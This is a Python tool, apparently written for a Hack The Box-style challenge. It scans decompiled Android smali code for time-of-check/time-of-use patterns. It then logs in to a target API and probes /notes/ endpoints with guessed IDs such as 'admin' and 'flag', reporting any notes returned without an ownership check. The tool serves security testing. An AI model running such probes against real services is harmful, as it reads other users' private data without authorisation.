#!/usr/bin/env python3
"""
Core module: TOCTOU Analyzer
Finds TOCTOU patterns in smali code and verifies them against the server.
Integrated into main pipeline after static analysis.
"""
import json
import re
import sys
from pathlib import Path
from typing import Dict, List, Optional, Tuple

import requests
from rich.console import Console
from rich.table import Table

console = Console()


class TOCTOUAnalyzer:
    """Analyzes TOCTOU vulnerabilities in smali and verifies on server."""

    def __init__(self, base_url: str = "", token: Optional[str] = None,
                 email: Optional[str] = None, password: Optional[str] = None,
                 smali_dir: Optional[str] = None, timeout: int = 10):
        self.base_url = base_url.rstrip("/") if base_url else ""
        if self.base_url and not self.base_url.endswith("/api"):
            self.base_url = f"{self.base_url}/api"
        self.token = token
        self.timeout = timeout
        self.smali_dir = Path(smali_dir) if smali_dir else None
        self.results: Dict = {
            "patterns_found": [],
            "server_verification": [],
            "exploitable": [],
        }
        if base_url:
            self._ensure_auth(email, password)

    def _ensure_auth(self, email, password):
        if self.token:
            return
        if not email or not password:
            return
        for ep in ["auth/register", "auth/login"]:
            try:
                r = requests.post(f"{self.base_url}/{ep}",
                                  json={"email": email, "password": password},
                                  timeout=self.timeout)
                data = r.json()
                if data.get("success") and data.get("token"):
                    self.token = data["token"]
                    return
            except Exception:
                pass

    def _headers(self) -> Dict[str, str]:
        return {"Authorization": f"Bearer {self.token}"} if self.token else {}

    def find_toctou_patterns(self, smali_dir: Optional[str] = None) -> List[Dict]:
        """Searches smali files for TOCTOU patterns: check-permission + sleep + load."""
        target_dir = Path(smali_dir) if smali_dir else self.smali_dir
        if not target_dir or not target_dir.exists():
            console.print("[yellow][!] No smali directory provided[/yellow]")
            return []

        console.print(f"\n[bold cyan][1/3] Scanning smali for TOCTOU patterns in {target_dir}[/bold cyan]")
        patterns = []

        for smali_file in target_dir.rglob("*.smali"):
            try:
                content = smali_file.read_text(errors="ignore")
            except Exception:
                continue

            has_check_permission = "check-permission" in content
            has_sleep = "Thread;->sleep" in content or "sleep(" in content
            has_iget_object = "iget-object" in content

            if has_check_permission and has_sleep and has_iget_object:
                # Find line numbers
                lines = content.split("\n")
                check_line = next((i for i, l in enumerate(lines) if "check-permission" in l), None)
                sleep_line = next((i for i, l in enumerate(lines) if "sleep" in l), None)

                if check_line is not None and sleep_line is not None:
                    gap = abs(sleep_line - check_line)
                    patterns.append({
                        "file": str(smali_file.relative_to(target_dir.parent)),
                        "check_line": check_line,
                        "sleep_line": sleep_line,
                        "gap_lines": gap,
                        "class": smali_file.stem,
                    })
                    console.print(f"  [green][TOCTOU][/green] {smali_file.name}: check@{check_line}, sleep@{sleep_line} (gap={gap})")

        self.results["patterns_found"] = patterns
        console.print(f"[+] Found {len(patterns)} TOCTOU patterns")
        return patterns

    def verify_on_server(self, my_note_id: str, target_ids: Optional[List[str]] = None) -> List[Dict]:
        """Verifies if TOCTOU is exploitable on the server."""
        if not self.base_url or not self.token:
            console.print("[yellow][!] No base_url/token — skipping server verification[/yellow]")
            return []

        if not target_ids:
            target_ids = ["1", "2", "admin", "flag", "secret", "root"]

        console.print(f"\n[bold cyan][2/3] Verifying TOCTOU on server[/bold cyan]")
        console.print(f"  My note ID: {my_note_id}")

        # Step 1: check-permission on my note
        r1 = self._req("GET", f"/notes/{my_note_id}/check-permission")
        check_ok = r1 and r1.status_code == 200 and r1.json().get("success")
        console.print(f"  check-permission on my note: {'[green]OK[/green]' if check_ok else '[red]FAIL[/red]'}")

        # Step 2: Try GET on target IDs (simulating TOCTOU)
        exploitable = []
        for tid in target_ids:
            r2 = self._req("GET", f"/notes/{tid}")
            if r2 and r2.status_code == 200:
                body = r2.json()
                exploitable.append({
                    "target_id": tid,
                    "status": 200,
                    "body": body,
                    "note": "Server returns note without ownership check!",
                })
                console.print(f"  [green][EXPLOITABLE][/green] GET /notes/{tid} → 200")
                if "content" in str(body) and "HTB{" in str(body):
                    console.print(f"  [red][FLAG FOUND][/red] {body}")
            elif r2 and r2.status_code == 403:
                console.print(f"  [yellow][BLOCKED][/yellow] GET /notes/{tid} → 403")
            else:
                status = r2.status_code if r2 else "ERR"
                console.print(f"  [dim]GET /notes/{tid} → {status}[/dim]")

        self.results["server_verification"] = [{
            "my_note_id": my_note_id,
            "check_permission_ok": check_ok,
            "target_ids_tested": target_ids,
        }]
        self.results["exploitable"] = exploitable
        return exploitable

    def _req(self, method: str, path: str) -> Optional[requests.Response]:
        try:
            url = f"{self.base_url}{path}"
            h = self._headers()
            if method == "GET":
                return requests.get(url, headers=h, timeout=self.timeout)
            elif method == "POST":
                return requests.post(url, headers=h, json={}, timeout=self.timeout)
        except Exception:
            return None

    def run(self, my_note_id: Optional[str] = None,
            target_ids: Optional[List[str]] = None) -> Dict:
        console.print(f"\n[bold magenta]=== TOCTOU Analysis ===[/bold magenta]")

        # Step 1: Find patterns in smali
        if self.smali_dir:
            self.find_toctou_patterns()

        # Step 2: Verify on server
        if my_note_id and self.base_url:
            self.verify_on_server(my_note_id, target_ids)
        else:
            console.print("[yellow][!] No my_note_id or base_url — skipping server verification[/yellow]")

        return self.results

    def save_report(self, output_path: str) -> str:
        Path(output_path).parent.mkdir(parents=True, exist_ok=True)
        with open(output_path, "w") as f:
            json.dump(self.results, f, indent=2, default=str)
        console.print(f"\n[green]Report saved: {output_path}[/green]")
        return output_path

    def print_summary(self):
        table = Table(title="TOCTOU Analysis Summary")
        table.add_column("Category", style="cyan")
        table.add_column("Count", justify="right", style="green")
        table.add_row("Patterns found", str(len(self.results["patterns_found"])))
        table.add_row("Server tests", str(len(self.results["server_verification"])))
        table.add_row("Exploitable", str(len(self.results["exploitable"])))
        console.print(table)


def run_from_cli():
    import argparse
    p = argparse.ArgumentParser(description="TOCTOU analyzer")
    p.add_argument("--base-url", default="")
    p.add_argument("--token", default=None)
    p.add_argument("--email", default=None)
    p.add_argument("--password", default=None)
    p.add_argument("--smali-dir", default=None)
    p.add_argument("--my-note-id", default=None)
    p.add_argument("--target-ids", nargs="+", default=None)
    p.add_argument("--output", default="reports/toctou_analysis.json")
    args = p.parse_args()

    analyzer = TOCTOUAnalyzer(
        base_url=args.base_url,
        token=args.token,
        email=args.email,
        password=args.password,
        smali_dir=args.smali_dir,
    )
    analyzer.run(my_note_id=args.my_note_id, target_ids=args.target_ids)
    analyzer.print_summary()
    analyzer.save_report(args.output)


if __name__ == "__main__":
    run_from_cli()
